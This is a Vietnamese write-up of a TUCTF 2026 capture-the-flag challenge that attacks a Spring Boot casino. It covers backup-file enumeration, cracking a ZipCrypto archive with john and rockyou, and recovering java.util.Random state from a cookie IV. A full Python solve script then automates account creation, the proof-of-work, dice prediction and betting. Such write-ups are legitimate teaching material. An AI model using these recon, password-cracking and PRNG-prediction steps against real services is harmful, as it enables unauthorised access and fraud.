---
title: "Bootleg Casino"
ctf: "TUCTF 2026"
date: 2026-12-05
summary: "IV trong cookie là output của cùng java.util.Random với seed game — khôi phục LCG state, đoán xúc xắc, nhân balance để mua flag."
tags:
  - prng
  - java
  - crypto
flag: "TUCTF{1f_u_h4d_7h3_ch4nc3_70_ch4ng3_ur_f473_w00dy4_1b8C1!ln}"
order: 4
---

## Tóm tắt

Đây là một casino viết bằng Spring Boot. Session-token factory dùng **cùng một `java.util.Random`** để sinh seed game (`nextLong`) và IV cho AES-CBC (`nextBytes`), trong khi IV lại được gửi **plaintext** trong cookie `bl_session`. Chỉ cần khôi phục state 48-bit của LCG từ IV rồi tua ngược về `nextLong()` là có thể dự đoán chính xác từng ván xúc xắc, nhân balance lên mốc $1,000,000 để mua flag.

## Cách giải

### Bước 1: Tìm `robots.txt`, lộ source và crack backup

`robots.txt` nằm ở đường dẫn cố định `/robots.txt` (RFC 9309) và thường không được link trong HTML. Sau khi xác định domain chạy Spring Boot, mình probe trực tiếp các file well-known trước khi brute-force:

```bash
for p in robots.txt sitemap.xml favicon.ico; do
  curl -s -o /dev/null -w "%{http_code} %{content_type} %{size_download} /$p\n" \
    "https://bootleg.tuctf.com/$p"
done
# 200 text/plain 38 /robots.txt
# 404 text/html  384 /sitemap.xml
# 404 text/html  384 /favicon.ico
```

`200 text/plain` (khác với 404 HTML của các path khác) xác nhận file tồn tại:

```bash
curl -s https://bootleg.tuctf.com/robots.txt
# Disallow: /bkup/
# Disallow: allowed.txt
```

Nếu không muốn đoán tay, chạy wordlist recon (`ffuf`/`feroxbuster`) với các path phổ biến cũng sẽ trúng `robots.txt`; nhưng vì đây là path cố định nên check trực tiếp nhanh hơn.

Hai dòng `Disallow` chỉ cho biết thư mục `/bkup/` và file `allowed.txt`, **không hề nói tên file backup**. `/bkup/` trả 404 khi list thư mục, nên đây là bước **enumerate tên file**: thử danh sách tên backup phổ biến (`backup`, `source`, `src`, `www`, `app`, `code`, `db`, `dump`, ...) với các đuôi `.zip`, `.tar.gz`, `.sql`, `.bak`, hoặc dùng wordlist:

```bash
for f in backup.zip source.zip src.zip www.zip app.zip code.zip db.zip dump.zip \
         backup.tar.gz backup.sql backup.bak; do
  curl -s -o /dev/null -w "%{http_code} %{size_download} /bkup/$f\n" \
    "https://bootleg.tuctf.com/bkup/$f"
done
# 200 9605 /bkup/backup.zip
```

`backup.zip` trả `200` với 9605 byte — chứa source Java, được bảo vệ bằng ZipCrypto. Mật khẩu nằm trong rockyou.

```bash
curl -s https://bootleg.tuctf.com/robots.txt     # Disallow: /bkup/ ; allowed.txt
curl -sO https://bootleg.tuctf.com/bkup/backup.zip

zip2john backup.zip > zip.hash
john zip.hash --wordlist=rockyou.txt             # -> sunflowers!
unzip -P 'sunflowers!' backup.zip

curl -s https://bootleg.tuctf.com/allowed.txt -o allowed.txt
```

Nếu không có `zip2john`/`john`, chỉ cần một chương trình kiểm tra ZipCrypto ~30 dòng: giải mã 12-byte encryption header và so byte cuối với byte cao của CRC entry. Toàn bộ 14.3 triệu mật khẩu rockyou chạy dưới 1 giây bằng C.

`allowed.txt` cần cho bước sau: server chỉ chấp nhận username có thể tách thành các từ trong danh sách này, và các chữ số `0`–`9` cũng nằm trong danh sách.

### Bước 2: Khôi phục RNG state từ cookie và dự đoán xúc xắc

`BLSessionTokenFactory.buildToken()` lấy seed game và IV từ cùng một generator, rồi gửi IV ra ngoài:

```java
Random rand = new Random();
node.put("rand", rand.nextLong());   // seed game (nằm mã hoá trong token)
...
rand.nextBytes(iv);                  // IV, và token là base64(iv) + "." + base64(ciphertext)
```

Mỗi ván, server dùng `rand` đó làm seed:

```java
long secretSauce = Long.valueOf(tokenFactory.getRand(parseToken(token)))
                 + getMatchNum(uid) + getCurrentGameNum();
Random rand = new Random(secretSauce);
int d1 = rand.nextInt(6) + 1, d2 = rand.nextInt(6) + 1;
```

`java.util.Random` là một LCG 48-bit. IV 16 byte chính là 4 output liên tiếp của `next(32)` (mỗi output ghi little-endian 4 byte), nên có thể khôi phục state bằng cách brute 16 bit thấp chưa biết; sau đó dùng modular inverse để tua ngược về 2 lần `next(32)` đã tạo ra `nextLong()`. `match` là số ván thắng trong game hiện tại (0 với account mới) và `gameNum` hiển thị trên trang chủ → biết seed của từng ván kế tiếp.

Script bên dưới tự đăng ký account (giải ALTCHA PBKDF2 proof-of-work), khôi phục `rand`, rồi cược toàn bộ balance vào tổng dự đoán cho đến khi đủ tiền mua flag.

```python
#!/usr/bin/env python3
# Bootleg Casino (TUCTF 2026) - full solve: register, leak Java Random state via
# the session cookie IV, predict every dice roll, buy the flag.
import base64, hashlib, http.cookiejar, json, random, re, time, urllib.parse, urllib.request

BASE = "https://bootleg.tuctf.com"
A, C, MASK48 = 0x5DEECE66D, 0xB, (1 << 48) - 1
AINV = pow(A, -1, 1 << 48)

# ---------------- ALTCHA (register) ----------------
def solve_altcha():
    ch = json.loads(urllib.request.urlopen(BASE + "/altcha").read())
    p = ch["parameters"]
    nonce, salt = bytes.fromhex(p["nonce"]), bytes.fromhex(p["salt"])
    prefix = bytes.fromhex(p["keyPrefix"])
    for counter in range(1 << 20):
        dk = hashlib.pbkdf2_hmac("sha512", nonce + counter.to_bytes(4, "big"),
                                salt, p["cost"], dklen=p.get("keyLength", 32))
        if dk.startswith(prefix):
            payload = {"challenge": {"parameters": p, "signature": ch["signature"]},
                       "solution": {"counter": counter, "derivedKey": dk.hex(), "time": 0}}
            return base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()
    raise RuntimeError("altcha not solved")

# ---------------- Java java.util.Random ----------------
class JavaRandom:
    def __init__(self, seed):
        self.s = (seed ^ A) & MASK48
    def next(self, bits):
        self.s = (self.s * A + C) & MASK48
        return self.s >> (48 - bits)
    def next_int(self, bound):
        while True:                       # non power-of-2: rejection sampling
            bits = self.next(31)
            val = bits % bound
            if bits - val + (bound - 1) < (1 << 31):   # no int overflow
                return val

def recover_rand(iv: bytes) -> int:
    # IV = 4 consecutive next(32) outputs, 4 bytes little-endian each
    o = [int.from_bytes(iv[i*4:i*4+4], "little") for i in range(4)]
    cands = []
    for low in range(1 << 16):            # unknown low 16 bits of the state
        s = (o[0] << 16) | low
        st = s
        for j in range(1, 4):
            st = (st * A + C) & MASK48
            if (st >> 16) != o[j]:
                break
        else:
            cands.append(s)
    if len(cands) != 1:
        raise RuntimeError(f"state candidates: {len(cands)}")
    s2 = cands[0]
    s1 = ((s2 - C) * AINV) & MASK48     # rewind the LCG twice
    s0 = ((s1 - C) * AINV) & MASK48
    u0, u1 = s0 >> 16, s1 >> 16         # first two next(32) -> nextLong()
    o0 = u0 - (1 << 32) if u0 >= (1 << 31) else u0
    o1 = u1 - (1 << 32) if u1 >= (1 << 31) else u1
    rand = ((o0 << 32) + o1) & ((1 << 64) - 1)
    return rand - (1 << 64) if rand >= (1 << 63) else rand

def dice_for(rand, match, game):
    seed = rand + match + game                       # Java long arithmetic
    seed = ((seed + (1 << 63)) % (1 << 64)) - (1 << 63)
    r = JavaRandom(seed)
    return r.next_int(6) + 1, r.next_int(6) + 1

def mult_for(total):
    return 29 // (6 - abs(total - 7))

# ---------------- HTTP session ----------------
jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

def get(path):
    return op.open(BASE + path).read().decode()

def post_json(path, obj):
    req = urllib.request.Request(BASE + path, data=json.dumps(obj).encode(),
                                 headers={"Content-Type": "application/json"}, method="POST")
    return json.loads(op.open(req).read())

def post_form(path, fields):
    data = urllib.parse.urlencode(fields).encode()
    return op.open(urllib.request.Request(BASE + path, data=data, method="POST")).read().decode()

def main():
    user = "wolf%06d" % random.randint(0, 999999)
    pw = "pw%08d" % random.randint(0, 99999999)
    post_form("/register", {"username": user, "password": pw, "altcha": solve_altcha()})
    post_form("/login", {"username": user, "password": pw})
    token = next(c.value for c in jar if c.name == "bl_session")
    iv = base64.b64decode(token.split(".")[0])
    rand = recover_rand(iv)
    print(f"[*] {user} | iv={iv.hex()} | recovered rand={rand}")

    body = get("/")
    game = int(re.search(r"Current Game</span><strong>#(\d+)", body).group(1))
    balance = int(re.search(r"Balance: \$<b[^>]*>(\d+)", get("/dice")).group(1))
    match = 0                                   # fresh account: no bets yet

    while balance < 1_000_000:
        body = get("/")
        g = int(re.search(r"Current Game</span><strong>#(\d+)", body).group(1))
        left = int(re.search(r'data-seconds="(\d+)"', body).group(1))
        if g != game:                           # new game: money/match were reset
            game, match = g, 0
            balance = int(re.search(r"Balance: \$<b[^>]*>(\d+)", get("/dice")).group(1))
        if left < 30:                           # don't straddle the 5-minute reset
            time.sleep(5)
            continue
        d1, d2 = dice_for(rand, match, game)
        total = d1 + d2
        j = post_json("/dice/roll", {"guess": total, "amount": balance})
        assert j["won"] and j["total"] == total, j
        balance += balance * mult_for(total)    # payout = bet * mult
        match += 1
        print(f"[*] game={game} match={match-1} bet on {total} ({d1}+{d2}) "
              f"mult={mult_for(total)} -> balance={balance}")

    page = post_form("/shop/buy", {"item": "flag"})
    flag = re.search(r"TUCTF\{[^}]+\}", page).group(0)
    print(f"[+] FLAG: {flag}")

if __name__ == "__main__":
    main()
```

Python 3.13, chỉ dùng standard library (không cần package ngoài).

### Bước 3: Chạy

```text
$ python3 solve.py
[*] wolf976045 | iv=5028a4f1a9f1094b0b97102af15de763 | recovered rand=-1431815510438384435
[*] game=42 match=0 bet on 7 (2+5) mult=4 -> balance=500
[*] game=42 match=1 bet on 3 (2+1) mult=14 -> balance=7500
[*] game=42 match=2 bet on 6 (5+1) mult=5 -> balance=45000
[*] game=42 match=3 bet on 4 (1+3) mult=9 -> balance=450000
[*] game=42 match=4 bet on 9 (4+5) mult=7 -> balance=3600000
[+] FLAG: TUCTF{1f_u_h4d_7h3_ch4nc3_70_ch4ng3_ur_f473_w00dy4_1b8C1!ln}
```

Mọi dự đoán đều khớp với kết quả server; chỉ 5 ván cược toàn bộ balance là đã vượt giá $1,000,000 của shop.

## Flag

```
TUCTF{1f_u_h4d_7h3_ch4nc3_70_ch4ng3_ur_f473_w00dy4_1b8C1!ln}
```
